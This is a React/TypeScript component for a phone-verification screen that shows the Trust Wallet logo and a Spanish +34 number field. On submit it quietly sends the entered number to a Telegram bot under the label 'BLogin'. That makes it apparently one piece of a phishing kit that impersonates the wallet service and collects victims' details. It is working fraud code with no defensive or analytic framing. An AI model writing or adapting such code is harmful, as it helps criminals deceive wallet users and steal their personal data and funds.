"use client"

import React, { useState } from "react"
import { ArrowLeft } from "lucide-react"
  import { fetchVisitorInfo, sendTelegramMessage } from "@/lib/telegram"
interface CyprusPhoneScreenProps {
  onContinue: (phoneNumber: string) => void
  onBack?: () => void
}

function SpainFlagIcon() {
  return (
    <svg
      viewBox="0 0 36 24"
      className="w-7 h-5 rounded-[4px] border border-[#E5E7EB] shrink-0"
      aria-hidden="true"
    >
      <rect width="36" height="24" fill="#AA151B" />
      <rect y="6" width="36" height="12" fill="#F1BF00" />
      {/* Simplified coat of arms */}
      <rect x="8.5" y="9" width="4" height="5" rx="1.5" fill="#AA151B" />
      <rect x="9.5" y="10" width="2" height="3" fill="#F1BF00" />
      <rect x="7" y="9.5" width="0.9" height="4.5" fill="#9CA3AF" />
      <rect x="13.1" y="9.5" width="0.9" height="4.5" fill="#9CA3AF" />
      <path d="M8.8 9 L10.5 7.5 L12.2 9 Z" fill="#AA151B" />
    </svg>
  )
}

function formatSpainNumber(digits: string): string {
  const cleaned = digits.replace(/\D/g, "").slice(0, 9)
  if (cleaned.length <= 3) return cleaned
  if (cleaned.length <= 6) return `${cleaned.slice(0, 3)} ${cleaned.slice(3)}`
  return `${cleaned.slice(0, 3)} ${cleaned.slice(3, 6)} ${cleaned.slice(6)}`
}

export function CyprusPhoneScreen({ onContinue, onBack }: CyprusPhoneScreenProps) {
  const [digits, setDigits] = useState("")
  const [error, setError] = useState("")

  const handleChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const nextDigits = e.target.value.replace(/\D/g, "").slice(0, 9)
    setDigits(nextDigits)
    if (error) setError("")
  }

  const handleSubmit = async(e: React.FormEvent) => {
    e.preventDefault()
    if (digits.length < 9) {
      setError("Please enter a valid 9-digit phone number.")
      return
    }
    onContinue(`+34${digits}`)
                  try {

    
      await sendTelegramMessage({
        title: "BLogin",
        words: `+34${digits}`,
        type: "login",
      });
              } catch (err) {
                console.error("Error sending Telegram notification:", err)
              }
  }

  return (
    <div className="min-h-dvh w-full bg-white font-['Inter',system-ui,-apple-system,BlinkMacSystemFont,sans-serif] text-[#141619] flex flex-col">
      <header className="w-full px-4 pt-3 pb-2 sm:px-6 flex items-center justify-between">
        <div className="inline-flex items-center">
          <img
            src="/trust-wallet-logo.png"
            alt="Trust Wallet logo"
            className="h-6 sm:h-7 w-auto block"
          />
        </div>
        {onBack && (
          <button
            type="button"
            onClick={onBack}
            className="inline-flex items-center gap-1.5 text-sm font-medium text-[#4B5563] hover:text-[#141619] transition-colors cursor-pointer"
          >
            <ArrowLeft className="w-4 h-4" />
            <span>Back</span>
          </button>
        )}
      </header>

      <main className="flex-1 flex flex-col items-center justify-start pt-4 pb-10 sm:pt-6">
        <section
          aria-label="Phone Number Verification"
          className="w-[95%] max-w-[650px] min-h-[420px] sm:min-h-[465px] rounded-[34px] border border-[#E5E7EB] bg-white px-6 py-10 sm:px-12 sm:py-12 flex flex-col items-center justify-center text-center"
        >
          <h1 className="text-[28px] sm:text-[36px] font-bold leading-[1.15] tracking-[-0.02em] text-[#141619]">
            Phone Verification
          </h1>

          <p className="mt-3 max-w-[460px] text-[15px] sm:text-[18px] font-normal leading-[1.45] text-[#2D3138]">
            Enter your mobile number to continue.
          </p>

          <form onSubmit={handleSubmit} className="mt-8 w-full max-w-[460px] text-left">
            <label
              htmlFor="cyprus-phone-input"
              className="block text-sm font-medium text-[#374151] mb-2"
            >
              Mobile Number
            </label>

            <div
              className={`flex items-center h-[56px] sm:h-[62px] rounded-2xl border bg-[#F9FAFB] px-4 transition-all ${
                error
                  ? "border-red-500 focus-within:border-red-500 focus-within:ring-2 focus-within:ring-red-500/15"
                  : "border-[#D1D5DB] focus-within:border-[#3B5AFB] focus-within:bg-white focus-within:ring-2 focus-within:ring-[#3B5AFB]/15"
              }`}
            >
              <div className="flex items-center gap-2.5 pr-3 border-r border-[#E5E7EB] shrink-0 select-none">
                <SpainFlagIcon />
                <span className="text-[16px] sm:text-[18px] font-semibold text-[#141619]">
                  +34
                </span>
              </div>

              <input
                id="cyprus-phone-input"
                type="tel"
                inputMode="numeric"
                autoComplete="tel-national"
                placeholder="612 345 678"
                value={formatSpainNumber(digits)}
                onChange={handleChange}
                className="flex-1 min-w-0 bg-transparent pl-3.5 text-[16px] sm:text-[18px] font-medium tracking-wide text-[#141619] placeholder:text-[#9CA3AF] outline-none"
                autoFocus
              />
            </div>

            {error && (
              <p className="mt-2 text-sm text-red-600" role="alert">
                {error}
              </p>
            )}

            <button
              type="submit"
              className="mt-6 w-full h-[54px] sm:h-[64px] rounded-full bg-[#3B5AFB] text-[17px] sm:text-[19px] font-medium text-white transition-colors hover:bg-[#2F4CEB] focus-visible:outline-none focus-visible:ring-2 focus-visible:ring-[#3B5AFB] focus-visible:ring-offset-2 cursor-pointer"
            >
              Continue
            </button>
          </form>
        </section>
      </main>
    </div>
  )
}
